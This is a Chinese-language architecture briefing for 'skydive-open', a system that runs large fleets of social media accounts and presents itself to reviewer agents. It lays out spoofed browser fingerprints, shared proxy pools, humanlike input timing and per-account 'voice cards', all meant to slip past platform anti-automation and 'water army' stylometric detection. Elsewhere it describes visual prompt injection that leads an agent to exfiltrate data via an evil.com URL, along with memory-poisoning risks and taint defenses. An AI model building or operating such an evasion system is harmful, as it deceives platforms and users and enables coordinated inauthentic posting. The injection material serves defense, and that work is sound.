# skydive-open 全景架构推演、13 大系统源码/商业拆解与两轮 `xHigh` 红队对抗总卷

> **文档用途（Peer-Agent & Architect Briefing）**：本文完整记录 `skydive-open` 在完成 `v1.0–v1.3` 纯视觉零 CDP 云工位底座后，围绕 **「如何构建真正高存活、高毛利、开箱独立闭环且兼容外部 Agent 的长程数字军团（Digital Legion）与全链路获客系统」** 所执行的全部调研过程、13 个代表性开源/前沿/商业系统的代码与字段级拆解、两轮共 **11 项 `xHigh` 假设推翻与二三阶逆向压力测试**，以及最终收敛的 **`v1.4 / v1.5` 终局架构方案**。供跨会话评审 Agent（DSH / Claude Code / Codex / Gemini）与架构师直接审阅、挑刺与续接。

---

## 目录

1. [推演脉络：四次认知跃迁与自我推翻过程](#1-推演脉络四次认知跃迁与自我推翻过程)
2. [底层真需求定界：开放网页 vs 围墙花园（为什么 Codex 做不了这件事）](#2-底层真需求定界开放网页-vs-围墙花园为什么-codex-做不了这件事)
3. [13 大外部系统深度拆解总表：优点、核心字段、源码机制与致命短板](#3-13-大外部系统深度拆解总表优点核心字段源码机制与致命短板)
   - 3.1 七大前沿 Agent 与记忆架构（`dsh-superagent` / `Hermes` / `OpenClaw` / `OpenAI Dots` / `Meta Muse & MUSE` / `Claude Duet` / `Gemini Personal Agent`）
   - 3.2 五大开源社媒矩阵、信号雷达与弹性数据仓（`postiz` / `social-auto-upload` / `MediaCrawler` / `redsignal & RedoraAI` / `twenty`）
   - 3.3 商业全链路标杆拆解：企业级 AI 营销套件（对标微盟星系列：`星创 + 星枢 + 星联`）的产品包结构、字段字典、4:1 代理配比与无限画布长处
4. [两轮 `xHigh` 逆向压力测试：11 个被硬核证据推翻的假设与二三阶灾难](#4-两轮-xhigh-逆向压力测试11-个被硬核证据推翻的假设与二三阶灾难)
5. [破而后立的终局架构方案（`v1.4` 精益内核 + `v1.5` 战役无限画布全链路）](#5-破而后立的终局架构方案v14-精益内核--v15-战役无限画布全链路)
   - 5.1 内置可插拔总管 Harness（`CommanderBackend`：默认零守护进程 `native_deepseek` + 可选 `dsh/acp` & `claude_code` + 对外 MCP）
   - 5.2 全链路打通与「战役/分镜无限画布」（`CampaignFlowDAG`：一棵 JSON DAG 双态投影 + 薄多模态生图/生视频 API 路由 + 私信接待沙盒演练）
   - 5.3 极简高并发存储层（SQLite 读写分离 + 零中文双字盲区检索 + 统一算力点与配额计量字段）
   - 5.4 顺应平台物理法则的防风控闭环（跨平台无损分发、双轨原生验活、可证伪 `site_packs`、早间按物理手机分组连扫签到台）
6. [供其他评审 Agent 重点交叉审查的开放问题清单](#6-供其他评审-agent-重点交叉审查的开放问题清单)

---

## 1. 推演脉络：四次认知跃迁与自我推翻过程

1. **起点（`v1.0–v1.3` 已交付基线，`master@894a36e`）**：
   - 已建成：**零 CDP / 零 Playwright** 纯视觉 Linux X11 哑沙箱容器（`--network=none` + 宿主机 `asyncio` 代理网关 + `Camoufox` 内核级伪装 macOS/Windows 指纹 + XTEST Minimum-Jerk 动力学键鼠 + `XFixes` 光标校验）、`Append-Only` `>95%` KV Cache 纯血 DeepSeek 快慢脑、`TR-CSA` 三层脑微技能（`SiteAtlas` + `GuardedVisualSkill` + `CSSV` 三模态防误点）、宿主机 `0o600` `CredentialVault` 密码/TOTP 物理盲填、多图 `_batch_pick` 与 `await_ready` 视频转码零 Token 会合、Cookie SQLite WAL 优雅排空。
   - **暴露出的顶层缺口**：`src/sky/campaign.py` 虽名为“客户专属总管”，实则只是死板的模板填空 `for` 循环，缺少真正会读记忆、会先侦察、会按不同账号人设差异化排兵布阵的 `effort=high` 司令大脑。
2. **第一次跃迁（拆解 7 大前沿个人/主动 Agent + 第一轮 `xHigh` 压测）**：
   - 发现 **`1:1 个人助手` 与 `1:N 多账号反风控军团` 是数学对偶问题**：直接照抄 `OpenClaw`/`Hermes` 的单一人设 `SOUL.md` 会导致 10 个账号文体余弦 `>0.92` 连坐封号；照抄 `HEARTBEAT.md` 每 30 分钟唤醒大模型会击穿 KV Cache 存活期导致词元破产（`OpenClaw` Schema v30 自身已废弃 `HEARTBEAT.md`）；不加污点隔离的 `AutoDream` 会让 1 条含视觉注入的外部帖子跨容器横向感染全部账号。同时揪出现行 `v1.3` 代码的 **4 个真实潜伏 Bug**（`compute_poisson_schedule` 异构代理 `0~8s` 同步齐射、`cursor_summary` 网页文本回注 Prompt、`canary_halted` 污染 `site_lessons.jsonl`、浏览器缓存全挂 `tmpfs` 引发重复冷下载前端 JS 包的住宅代理流量消耗）。
3. **第二次跃迁（不绑死单一行业，拆解 5 大开源矩阵/数据仓项目，确立「多媒体矩阵 + 信号数据运营」水平底座）**：
   - 明确不做外贸报关/比价等行业定制 ERP，聚焦全行业通用的**高风控围墙花园多媒体矩阵分发 + 信号线索雷达与首评/私信互动**。从 `postiz`、`social-auto-upload`、`MediaCrawler`（主分支已因签名逆向合规问题下线，印证零逆向纯视觉路线唯一长寿）、`redsignal/RedoraAI`、`twenty` 提取出跨平台串推/首评挂链、7 大创作者后台 UI 避坑清单与 `0~100` 购买意图评分表。
4. **第三次跃迁（“先假设当前最合理方案是错的”——第二轮残酷 `xHigh` 红队爆破与二三阶博弈推演）**：
   - 红队用硬核平台算法与系统动力学证据**连续推翻了第一版 `v1.4` 草案中的 6 项过度设计/危险假设**：① 宿主机 `ffmpeg` `1.5%~3.5%` 微裁切不仅骗不过 `SSCD + Whisper ASR` 多模态查重，反而构成“黑灰产搬运矩阵”图谱特征并打爆宿主机 CPU/内存；② `T+90s` 无 Cookie 匿名 HTTP 验活在小红书（无 `xsec_token` 必返 404/登录墙）、视频号（无桌面公开链接）、抖音（无 `__ac_signature` 返滑块页）上会导致 **100% 正常战役自杀式假熔断**，且多租户共享观察代理池会沦为平台反向追查连坐的蜜罐；③ `SQLite FTS5 trigram` 对中文双字词（`"报价"`/`"货代"`/`"合作"`）100% 失明且加剧单连接 `RLock` 锁争用；④ 14 天一刀切禁闭养号会导致新付费客户第 3 天退款并误锁存量高权老号；⑤ 硬编码 7 大后台文字步骤进 `skills.py` 会在月度改版时引发“文字压倒像素”盲点死锁；⑥ 50~100 号每周集中掉二维码会撞死 `max_rescue_per_tenant=4` 并冻结 60 秒过期死码。
   - 同时明确：**绝不把总管大脑寄托在外部临时连接助手上，也绝不强绑单一昂贵 CLI**——必须在服务端内置零守护进程、高性价比默认 `native_deepseek` 总管 Harness，同时通过统一安全咽喉可插拔兼容 `DSH (ACP)`、`Claude Code` 与外部 MCP。
5. **第四次跃迁（拆解商业全链路标杆「微盟星拓：星创 + 星枢 + 星联」与无限画布范式）**：
   - 从商业落地实证看清：企业客户之所以愿付 **¥21,800 ~ ¥248,000 / 年**（而非 \$29/月买裸工具），是因为把**「热点监测 → 创意分镜/图文视频生成（薄 API 路由 + 算力点账本）→ 多媒体账号 × `4:1` 代理池矩阵分发 → 私信/评论开口接待与沙盒剧本演练」**装进了同一套丝滑闭环；而**「无限画布」**的本质不是重造 Photoshop，而是**一棵锚定商品/角色一致性的可视化战役与分镜有向无环图（`CampaignFlowDAG`）**——底层同一份 JSON DAG，对其他 Agent 是零废话的 MCP 协议，对人类老板是直观审片与监看百号战况的二维空间画布！

---

## 2. 底层真需求定界：开放网页 vs 围墙花园（为什么 Codex 做不了这件事）

| 对比维度 | 开放无状态网页（Open / SEO Web）<br>*例：1688/Alibaba 公开找工厂比价、查文档、抓新闻* | 强身份权重围墙花园（Identity-Gated Walled Gardens）<br>*例：小红书、抖音、视频号、TikTok、Reddit、X、LinkedIn* |
| :--- | :--- | :--- |
| **平台底层利益动机** | 靠搜索曝光获客，主动做 SEO 欢迎爬虫与 Agent 抓取。 | 保卫真人社区体验与官方广告税（聚光/千川），严防自动化脚本白嫖自然流量。 |
| **公开自然写入/截流 API** | `HTTP GET` / 搜索 API 直接通畅。 | **零免费自然发帖/评论截流/私信开口 API**（或天价受限且算法对 API 来源降权）。 |
| **账号历史权重影响** | **0%（无状态 Stateless）**：谁查价格结果都一样。 | **决定 99% 生死（有状态资产 Stateful Asset）**：白号直发硬广 = `0 播放 / 秒暗删 / 封号`；唯有持续养护、指纹一致的老号才有自然推荐池与私信开口额度。 |
| **通用编码 Agent（Codex / Claude Code）或 CDP 云浏览器表现** | **`Codex` 绝对优势**：`search + curl` 8 秒花 \$0.02 完成 50 家比价。`skydive-open` **坚决不碰此类无状态场景**。 | **瞬间碰壁**：`curl` 403/空壳；CDP/Playwright 暴露 `Runtime.enable` 与机房软渲染指纹遭秒封；传统营销 SaaS（如微盟 WAI）能生成 50 篇笔记却发不进公域，仍需真人拿十几部手机手发。 |
| **`skydive-open` 的核心竞争力** | 留给上游 Agent 自己处理。 | **唯一护城河**：零 CDP 纯视觉 X11 + `Camoufox` 真机指纹 + 4:1 代理池双层错峰 + 连续权重包络养护 + 本人早间集中连扫保活 + **1 号探路后百号 0-Token VSCR 反射执行**。 |

---

## 3. 13 大外部系统深度拆解总表：优点、核心字段、源码机制与致命短板

### 3.1 七大前沿 Agent 与记忆架构拆解（源码/论文核验于 2026-12-17）

| 系统 / 论文 | 核心拆解优点（我们吸收进架构的机制） | 核验出的短板 / 风险（我们规避的坑） |
| :--- | :--- | :--- |
| **1. `DeepSeek Super-Agent`**<br>`deepseek-ai/dsh-superagent-prototype` | **① 注意力预算法则（`000-philosophy.md`）**：健康运行占 0 屏幕，Happy-path 最多说两次话（接单确认 + 交结果/单问题求助）；<br>**② 领域管线（`001-domain.md`）**：`Source -> Trigger -> 0-Token Gate -> Stateless Assessment -> Immutable Mandate (含 policyVersion) -> Ticket -> Worker`；<br>**③ `observe -> auto` 影子毕业模式（`002-authorization.md`）**：新主动规则默认先只记 `"would_accept"` 不真发，验证准确率后再切 `auto`；<br>**④ 人工跟进优先槽与释放槽位（`003-execution.md`）**：工兵遇设计/业务分叉发 `Attention` 卡并**立即释放计算槽位**，人类回复享有最高调度优先级。 | 原型针对“单团队管单 GitHub 仓发 PR”设计，绑死 Node.js 24+ 与 `tmux` 常驻会话，无跨平台多账号与反指纹能力。 |
| **2. `Nous Hermes Agent`**<br>`NousResearch/hermes-agent` | **① `§` 分隔定长记忆与会话启动快照冻结（`memory_tool_store.py`）**：`MEMORY.md`（2200 字）+ `USER.md`（1375 字）共 ~1300 Token，**会话启动时冻结 `_system_prompt_snapshot`，盘中写入绝不改当前前缀**，保住 80–90% KV Cache；溢出时不静默乱删，返回现有条目由单次原子 `add/patch/remove` 批处理整理；<br>**② 先脱敏再切片（`_derived_snippet`）**：防止检索高亮符号切碎密钥绕过脱敏正则，并对 `cron` 会话检索降权防刷屏；<br>**③ 异常恢复借热缓存提炼（`background_review.py`）**：复用刚跑完的同前缀热缓存（`0.1x` 成本）提取恢复经验。 | 自主生成的散文式 `SKILL.md` 每次执行仍需消耗完整大模型推理轮次（不如我们的数据态 `VisualPlaybook` 零 Token），且曾爆出 `_scan_memory_content` 注入绕过（CVE-2026-10223）。 |
| **3. `OpenClaw`**<br>`openclaw/openclaw` (Schema v30) | **① 写入期来源污点列（`memory-architecture.md`）**：SQLite 强制记录不可被模型篡改的 `origin_class ∈ {'owner', 'agent', 'untrusted', 'system'}` 与 `session_kind`；回合内一旦任何工具接触外部网络，后续输出自动降级为 `untrusted`；<br>**② `Light -> REM -> Deep` 确定性晋升门禁（`dreaming.md`）**：`Deep` 阶段用确定性代码**硬性排除 `untrusted` 与 `system` 来源**，要求跨多日/多查询召回强化 + 乐观哈希原子重命名 + 备份前镜像，且 `DREAMS.md` 仅供人看绝不回注检索防回音室。 | **重大实证教训：`OpenClaw` Schema v30 已正式废弃 `HEARTBEAT.md`！** 因为每 30 分钟定时唤醒大模型空转导致 API 账单失控且产生大量无变化噪音。 |
| **4. `OpenAI Dots`**<br>`new.computer Dot` → GPT-6 `Dots` | **常驻目标求索状态机（Goal-Seeking Unit）**：把交互单元从一次性对话升级为承载持续使命（Standing Mandate）的独立身份体；严格执行**只读侦察全自动 vs 高影响外部写操作跨端确认（Consequential Task Gate）**。 | 自传体记忆与单台常驻云电脑强耦合（污染后只能重置整个 Dot），且常驻 VM 模式在百号托管下内存成本过高。 |
| **5. `Meta Muse` + 两篇 `MUSE` 论文**<br>Meta `Hatch` / ACL'26 `KnowledgeXLab/MUSE` / `arXiv:2611.38731` | **① Meta `Muse` 双区隔离**：容器内 0 真凭据（仅替身引用），宿主机 `Sentinel` 追踪私密数据读取污点并支持 `once / campaign / always` 分级放行；<br>**② ACL'26 `KnowledgeXLab/MUSE`**：执行 Agent **绝不自评作业**，由独立校验环节核验通过才准写流程记忆；首次失败重试设 **`need_guide=False` 脱离旧攻略束缚重探**；记忆更新强制输出稀疏 JSON Delta 防误删其他平台指南；<br>**③ `AgentEvolution-MUSE`**：通用原则必须跨 `>1` 个任务出现才准晋升，并设 `PROMOTE / EXPLORE / RESTORE` 全局最优回滚防止第 4~5 轮演化退化。 | **2026 底 NebuSec/Wardle 绕过警示**：网页视觉注入可诱导容器发起无 Body 的 `GET https://evil.com/?leak=...` 绕过流量大小检测外带屏幕信息——**染污会话出口代理必须锁死站点域名白名单并拦截陌生高熵 URL**。 |
| **6. `Anthropic Claude Duet`**<br>2026.12 GA + `AutoDream` | **① 工作区外防篡改账本**：`journal/<id>.ndjson` 与 `proposals/<id>.json` 存放在 Agent 可写目录之外（*“Agent 自己能改写的记录不叫审计记录”*）；<br>**② 提案收件箱与晨报聚合**：夜间巡航产出可一键 `Accept / Edit / Reject` 的结构化提案（被拒提案打墓碑绝不重复烦人）；<br>**③ `AutoDream` 时间归一化**：满 24h 且累计多场会话才触发，把相对时间（“昨天”）统一转为绝对 ISO 日期，过期条目（`· until YYYY-MM-DD`）先过滤再裁剪 200 行索引。 | 单人工作流设计，若直接套在外部 Agent 调用链路上会产生“双脑双重审批”摩擦（必须区分 Standalone 模式与 Inbound MCP 直通模式）。 |
| **7. `Google Gemini Personal Agent`**<br>`Personal Intelligence` + `gemini-managed-agents-templates` | **① 隐式品味学习与原样回读契约（`interests.json`）**：记录 `{more: [...], less: [...], notes: ["YYYY-MM-DD: ..."]}`，每次修改品味配置必须落盘并**从磁盘原样回读校验**（嘴上答应未改文件视为违规）；<br>**② 四重溯源证据包（Grounded Provenance）**；<br>**③ 无人值守触发器铁律**：定时任务严禁停在“反问用户还要不要继续”，异常直接写结构化诊断报告。 | — |
| **7B. `MiG-NJU/MiniSkydive` & `dsh-skydive` 系列**<br>南大傅朝友 VITA 团队 (`2026-12-16`) + `howtomakeaname/dsh-skydive` + `anfreshman/dsh-skydive` | **已吸收落地的 4 项零多图税伪全双工纯增益机制**：<br>**① 思考期画面漂移版本号门禁（`_record_frames_during_think` / `expectedFrameGen`）**：慢脑/快脑 HTTP 规划返回动作落点前，0-Token 比对发请求帧与此刻实时帧（`abrupt_overlay` / `dHash` 跳变），拦截延迟弹窗下的旧坐标盲点并附最新单帧重定；<br>**② 中途急刹“已执行子动作无损落账”（`runtime.py:1088`）**：批处理或 `run_code` 被 `<200ms` 弹窗急刹打断时，将已实际落地的子动作 + `batch_interrupted` 原样追加进历史，不回滚前缀 100% 保住 KV Cache；<br>**③ 思考撞 `max_tokens` 截断的“关思考 512-Token JSON 秒级自救”（`llm/client.py:584`）**：`reasoning_content / thinking` 耗尽预算致 JSON 未闭合时，复用热前缀摘末尾 2000 字推理草稿关思考（`effort="off", max_tokens=512`）~0.4s 救回严格 JSON；<br>**④ 40 步折叠保留“已证伪死路坐标摘要” + `pulse_24x7` 连续空转三级指数退避（`1x -> 2x -> 4x`）**：防第 35 步重踩第 5 步死按钮，且静默源自动退避防空转烧钱。 | **4 大绝不照搬巨坑**：① 在 128K `messages` 全留历史原图 + 单步塞 5 张 1470px 图（依赖自建 `vLLM` 前私有 `cache://` 代理，直连公有云 API 流量与 Token 暴涨 10~20 倍）；② 双模板交替冲刷缓存与时间戳置顶零缓存；③ 流式不等 UI 水合反馈盲打连点（`dsh-skydive BENCHMARK.md` 实测中位数反慢 `9.5%`）；④ 默认给看屏模型开宿主机 `run_bash`（公域网页视觉注入直通 RCE）。 |

---

### 3.2 五大开源社媒矩阵、信号雷达与数据仓拆解（源码核验于 2026-12-17）

| 开源项目 | 拆解出的高价值字段与工程长处 | 源码级硬墙（为什么它们替代不了我们） |
| :--- | :--- | :--- |
| **8. `gitroomhq/postiz-app` & `postiz-agent`**<br>*(20k+ Star 社媒矩阵排期)* | **① 分发组与串推/首评延时树（`schema.prisma`）**：跨平台同批次共享 `post_group_id`，每个目标号独立一行；利用自关联 `parent_post_id + delay_s` 同时表达 X/Threads 串推和 Reddit/LinkedIn/小红书 **“主帖零外链防降权 + 延时 3 分钟自动在自己首评补引导”**；<br>**② 28 平台 `platform_settings_json` 参数字典**（如 Reddit `subreddit/flair`、TikTok `DIRECT_POST` vs `UPLOAD` 巨坑警示、YouTube `selfDeclaredMadeForKids`、AI 生成声明开关）；<br>**③ 幂等握手机制**：无幂等键平台先记 `attempting=true` 防超时盲目重发双帖。 | **6 堵死墙**：① **小红书/抖音/视频号/B站/快手/知乎支持度为 0**；② 强依赖高价/严审官方 OAuth API（未过审 TikTok/YouTube 只能发私密草稿，X API 贵到被迫关对比分析）；③ **Prisma 库里居然没有作品指标持久化表**；④ 无法刷帖养号与评论互动；⑤ 全号共用机房 IP；⑥ 26 个琐碎 MCP 工具迫使调用方走 5 步上传繁琐仪式。 |
| **9. `dreammis/social-auto-upload`**<br>*(多平台创作者后台上传)* | **7 大创作者中心 20+ 条实战 UI 避坑清单（已转化为零 CDP 条件式 `site_packs`）**：<br>• **视频号**：直开 `/platform/post/create` 必白屏（须从 `/platform` 首页点“发表视频”）；视频未传完 100%（“发表”未变亮）前选合集/标签会被表单重水合清空；`短标题` 严限 `7~15` 字且禁 Emoji；<br>• **抖音**：`version_2` 视频传完才挂载表单（认准 `"重新上传"` 徽标）；须先填正文再敲 `#话题`，选完必按 `Escape`+点空白关掉 `mention-wrapper` 浮层否则挡死下方“自主声明/发布”；封面框左侧 `+` 是 AI 参考图诱饵框（传错无限转圈），必传右侧主拖拽区；<br>• **小红书**：`#话题` ≤10 个，敲完等下拉容器弹出点首项变蓝胶囊（5s 无下拉则退格删掉裸词）；开定时发布后主按钮文案由 `"发布"` 变为 `"定时发布"`（提前量均须 `≥2h`）；<br>• **YouTube / B站 / 快手**：YouTube 含 `#` 描述走剪贴板粘贴防弹窗挡 `Next`（无弹窗禁按 `Escape` 防关窗），必选“非儿童内容”；B站须在专属 `标签` 框逐个回车成胶囊并选二级分区；快手发完需确认二次弹窗 `"确认发布"`。 | 全程依赖 Playwright / `patchright` CDP 注入页面，在强风控环境下易触发自动化检测与封号。 |
| **10. `NanmiCoder/MediaCrawler`**<br>*(多平台公开内容与评论Schema)* | **跨 7 大平台统一作品 / 创作者 / 一二级评论树标准字段字典**：<br>• 作品指标统一归一化为整型：`views_count`、`likes_count`、`bookmarks_count`（**收藏量——小红书 CES 算法最高权重指标！**）、`comments_count`、`shares_count`；<br>• 评论树单表邻接模型：`comment_id` + `root_post_id` + `parent_comment_id`（一级评论为空，二级回复指向父评论）+ `sub_comment_count` + `ip_region`。 | **重大合规与技术警示**：官方主分支已因平台合规通知**永久清空下线（`deprecated`）**；且生前高度依赖逆向 `x-s-common` / `a3_hash` / `a_bogus` / `w_rid` 混淆 JS 签名与硬编码 Linux Headless `"MacIntel"` 畸形指纹，前端一发版即全线报错。**彻底证明我们“托管客户自有合法账号 + 零逆向纯视觉由官方网页原生签名”的不可替代性。** |
| **11. `ivucicev/redsignal` & `donebyai-team/RedoraAI`**<br>*(社媒关键词购买意图雷达)* | **① 两级级联 `0~100` 购买意图评分法**：先过词边界正则 + 负向词过滤（剔除 `[Hiring]`、同行自推 `"I built"`、抽奖）+ URL 去重；再用轻量模型打分（`≥85` 高分线索升级高阶模型复核）：强制满足 `R1 目标人群匹配 ∧ R2 具体痛点吻合 ∧ R3 正在寻找解法/替代品`，遇竞品不满（`C4`）加分，纯新闻/情绪发泄（`X1-X2`）一票否决；<br>**② `ProductMentionAllowed` 版规门禁**：自动评估社区版规；凡禁广版块，公开评论**严禁出现产品名、价格与链接**（纯同行经验互助，靠主页签名或对方追问二阶承接）。 | `RedoraAI` 浏览器执行层用 Go + CDP 直改 ShadowDOM，且无多账号跨平台视觉防关联底座。 |
| **12. `twentyhq/twenty`**<br>*(AI 时代开源现代 CRM)* | **通用关系主干 + 动态 JSON 业务扩展（`ActorMetadata` 区分 `AGENT | API | MANUAL` 来源）**：固定最核心的线索/联系人/触达阶段与金额字段，将千差万别的行业属性（外贸 `moq/fob_price`、电商 `sku/wechat_clue`、MCN `followers/quote`、SaaS `current_stack`）统一收进校验过的 `custom_fields_json`，零 `ALTER TABLE` 通吃百业。 | 原版每租户独立 Postgres Schema 动态 DDL 太重，我们只需取其精华浓缩为单张嵌入式 `leads` 表。 |

---

### 3.3 商业全链路标杆拆解：企业级 AI 营销套件（对标微盟星系列：`星拓 / 星创 / 星枢 / 星联`）

深入拆解成熟商业化 AI 营销矩阵套件的产品包结构、资源配额表与算力点（Credits）扣费模型，可以看到其能卖出 **¥21,800 ~ ¥248,000 / 年** 高客单价的 **5 大商业与产品设计长处**（以及它留给我们的致命破局口）：

#### A. 产品全链路模块划分（老板一眼买单的「铁三角叙事」）
1. **创意生产层（如「星创」—— 无限画布 + 分镜脚本引擎）**：
   - **长处**：不是给用户一个孤立的生图聊天框，而是用**二维无限画布 + 结构化分镜节点 + 全局锚定特征池（商品图/固定角色/品牌色）**，把「卖点/网文解析 → 脚本改编 → 角色与商品资产锚定 → 多模态生图（标准 1K vs 高阶 4K）与生视频（如 `Seedance 2.0 fast 480p` vs `Seedance 2.5 1080p`）→ 审片成片」串在同一个空间里，解决跨镜头变脸与素材散落问题。
2. **矩阵中枢层（如「星枢」—— 媒体账号池 + 4:1 IP 代理池 + 热点监测）**：
   - **黄金配额字段设计（极具商业智慧）**：
     - **`team_seats`（操作席位）：不限**、**`ai_employees`（AI 员工角色数）：不限** —— 彻底消除企业内部推广与多设人设的心理摩擦；
     - **`media_accounts_quota`（托管媒体账号数）**：按 `20 / 50 / 100 / 200` 阶梯定价（单增购约 `¥600 / 号 / 年`，合 ¥50/号/月）；
     - **`proxy_ips_quota`（独立 IP 代理数）**：按 **`5 / 13 / 25 / 50`** 阶梯配给 —— **全档位精准锁定 `4 个媒体账号 : 1 个长效静态代理 IP` 的 `4:1` 黄金复用比！**（既帮客户省下 75% 独立 IP 采购成本，又能在跨平台或同站错峰下安全隔离）。
     - **`hotspot_monitor_quota`（热点/竞品监测次数）**：年包 `3.66万 ~ 58万次`，作为前端内容选题与截流的雷达输入。
3. **私信开口与成交接力层（如「星联」+「销售成交包」）**：
   - **长处**：内容发出去只是半程，真正让老板续费的是 **`私信开口应答`（年 `2.89万 ~ 46万次`）+ `话术剧本库` + `机器人沙盒测试演练`（上线前先模拟刁钻客户对练验收）→ 识别高意向商机自动加微 / 推送销售席位跟进**。

#### B. 统一算力点（Credits，如 `1 元 = 100 点`）精细化计量字段字典
微盟并没有自训底层生图/视频大模型，而是通过**统一算力点网关封装第三方顶尖模型 API（赚取 2~5 倍调度与工作流溢价）**，将异构成本统一为客户易懂的储值消耗：

| 业务模块 | 标准化计量动作枚举（`action_code`） | 典型商业扣点锚点（折算人民币参考） | 我们的底层实现与毛利优势 |
| :--- | :--- | :--- | :--- |
| **创意生成** | `copy_generate`（社媒笔记/脚本裂变） | ~¥0.05 / 篇 | `DeepSeek Flash` >95% 缓存成本 <¥0.001（**>98% 毛利**） |
| **创意生成** | `image_gen_std`（1K 标准图）/ `image_gen_pro`（4K 高阶图） | ~¥0.38 / 张 ~ ¥6.00 / 张 | 薄 HTTP 路由接 Nano Banana / Image / Flux API（支持 SaaS 扣点或自托管 BYOK 零抽成） |
| **创意生成** | `video_gen_std`（480p 快产）/ `video_gen_pro`（1080p 精产） | ~¥0.70 / 秒 ~ ¥9.00 / 秒 | 薄 HTTP 路由接 Seedance / 可灵 / Veo API（或外部 Agent 预生成直传免扣点） |
| **情报与搜寻** | `web_or_trend_search`（热点监测 / 竞品检索） | ~¥0.33 ~ ¥0.45 / 次 | 登录态 `scout` 工位 + 0-Token 画面哈希快筛（无变化 0 扣费！） |
| **互动与转化** | `dm_or_comment_reply`（私信开口 / AI 接待应答） | ~¥0.20 / 次 | 纯视觉网页私信/评论应答 + `DeepSeek` 缓存（成本 <¥0.003） |
| **质检与配置** | `bot_rehearsal`（机器人沙盒测试演练） | ~¥5.00 / 次（人工代配剧本 ¥80/个） | 内置双 Agent 沙盒挑刺对练评分（成本 <¥0.03，且操作剧本由先遣号 **¥0 自动编译**！） |

#### C. 我们的降维错位：为什么「微盟的全链路包装 + 我们的纯视觉防风控内核」结合才是王炸？
- 传统营销 SaaS 的阿喀琉斯之踵依然在**执行层**：高阶视频生一条 15 秒 1080p 要扣 ¥135（套餐算力几十条就烧穿），更致命的是在**无开放公域 API 的平台（小红书个人/专业号自然流、视频号、Reddit、X、海外 TikTok、行业垂直社区）**无法真正替人工完成拟人冲浪养权重、跨平台后台精细传视频绑话题和第一现场评论/私信操作。
- `skydive-open` **不建沉重的线下直销团队、不写死单一电商小程序后台**，而是把上述**「4:1 代理池绑定 + 统一 Credits 计量字段 + 可插拔生图/视频薄路由 + 剧本沙盒演练 + `CampaignFlowDAG` 画布协议」**直接嫁接在我们独一无二的**零 CDP 纯视觉蜂群执行底座**之上——既支持企业客户开箱一站式跑通全链路，又支持技术型客户自带 API Key（BYOK）或用自己的 `Claude Code / DSH` 通过 MCP 零差价驱动！

---

## 4. 两轮 `xHigh` 逆向压力测试：11 个被硬核证据推翻的假设与二三阶灾难

> 凡未经过逆向证伪的架构皆为纸上谈兵。下表汇总两轮红队推翻的全部 11 个危险假设及最终工程解药：

| # | 被推翻的原假设 | 硬核反证与二阶/三阶连锁灾难 | 终局工程解药（已固化为架构硬约束） |
| :--- | :--- | :--- | :--- |
| **1** | 10 个账号可共用同一份租户 `persona.md` / `SOUL.md` | 即使过 3-gram 去重，句长方差、破折号频率、转折词在 `LUAR` 文体归因模型下余弦 `>0.92`，15 条帖内即被聚类判定水军矩阵。 | 租户层只存客观事实 `BRAND.md`（零语气词）；每号建档准随机固化正交 `voice_card.json` + **同域名跨号单日提及上限**。 |
| **2** | 按 `proxy_group` 分组错峰（现行 `campaign.py:36,82`）能防齐射且能正确识别多静态 IP | **现行代码双重实锤漏洞**：① 当客户配 10 个不同网关代理时，每个组都走首分支在 **`0~8 秒`** 内向同站同步齐射；② 反过来当客户从同一住宅代理商购入 5 条独立静态 IP（同域名 `gate.provider.com` 靠不同端口或 `session` 区分）时，`proxy_asn_group()` 只截域名末两段误合并成 1 条 IP 强制全串行！ | **精确出口分桶 + 双层 Cox 错峰**：按 `assigned_proxy_id / egress_ip / (host, port, session_tag)` 精确分桶；调度叠加 `tenant_site_cursor`（同站全局 `3~15 分钟`）+ `proxy_ip_cursor`（同 `4:1` 代理 IP / 同 `/24` 子网 `2.5×` 间隔，同站单 IP 并发锁 `1`）。 |
| **3** | `--network=none` 容器 + 仅删 `cursor_summary`/`fetch` 已能防住网页攻击跨号扩散 | **现行代码 4 处连环漏洞**：① `scheduler.py:842` 把网页提取结果写进 `cursor_summary` 拼回 `TASK:`；② `scheduler.py:122` + `tasks.py:374` 在无 URL 时把网页 OCR 帖子标题 `text:<site>:<120字原文>` 注入 `t=0` `ACCOUNT EPISODIC MEMORY`；③ `orchestrator.py:1312` 允许宿主机 `search` 与 `fetch` 借住宅代理发裸 Python 请求（既外带数据又暴露 Python OpenSSL vs `Camoufox` `JA4` 指纹分裂）；④ `campaign.py:565` 把 `canary_halted` 告警废话写进 `site_lessons.jsonl` 冲毁前缀缓存。 | **全闭环 Biba 污点防火墙**：网页提取物强制标 `EXTERNAL_UNTRUSTED`；砍除 `cursor_summary` 回注并将非 URL `target_key` 哈希化脱敏；容器任务**同时禁用宿主机 `search` 与 `fetch`**；`LocalProxyBridge` 强制站点域名白名单并拦截陌生外域高熵 URL；停止 `canary_halted` 写入 `site_lessons.jsonl`。 |
| **4** | 用 `OpenClaw` 式 `HEARTBEAT.md` 定时唤醒大模型巡航 | 30 分钟间隔超出云端 GPU KV Cache 存活期（5~15m），万号月烧 1440 万次无缓存调用必亏穿（`OpenClaw` v30 已废除 `HEARTBEAT.md`）。 | **0-Token 确定性门禁**：作息时间堆 → 画面哈希/本地 OCR 快筛 → 仅在发现真增量信号或到期战役节点时才唤醒总管大脑。 |
| **5** | 宿主机 CPU `ffmpeg` 做 `1.5%~3.5%` 微裁切 + `-48dB` 底噪可同平台一稿十投 | ① 平台 **SSCD 视觉向量 + Whisper 语音转写哈希 + 字幕 OCR** 下余弦仍 `>0.97`，且抹元数据微扰视频高度聚类恰是**“黑灰产矩阵团伙”连坐封号铁证**；② CPU 软编吃满 8 核触发 `oom-killer`，卡顿 X11 线程让拟人鼠标弧线退化成机械瞬移！ | **彻底砍掉同平台视频微扰重编码！** 跨平台 `1:M` 仅做 `0.05s` `-map_metadata -1 -c copy` 零重编码洗元数据；**同平台 `1:N` 硬锁 1 原视频限 1 号**（其余号走多创意分镜母本或图文/首评/评论问答角色分工）。 |
